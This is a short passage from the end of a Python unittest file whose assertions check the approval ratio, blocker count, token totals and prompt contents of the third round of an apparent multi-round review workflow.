            self.assertGreaterEqual(detail_r3["snapshot"]["approval_ratio"], 1.0)
            self.assertEqual(detail_r3["snapshot"]["open_blockers_count"], 0)
            self.assertGreater(detail_r3["verdict"]["total_tokens"], r2_tokens)
            self.assertTrue(any("baseline_r1_content" in p for p in observed_r3_blind_prompts))
            self.assertTrue(any("prior_patch_notes" in p for p in observed_r3_blind_prompts))


if __name__ == "__main__":
    unittest.main()
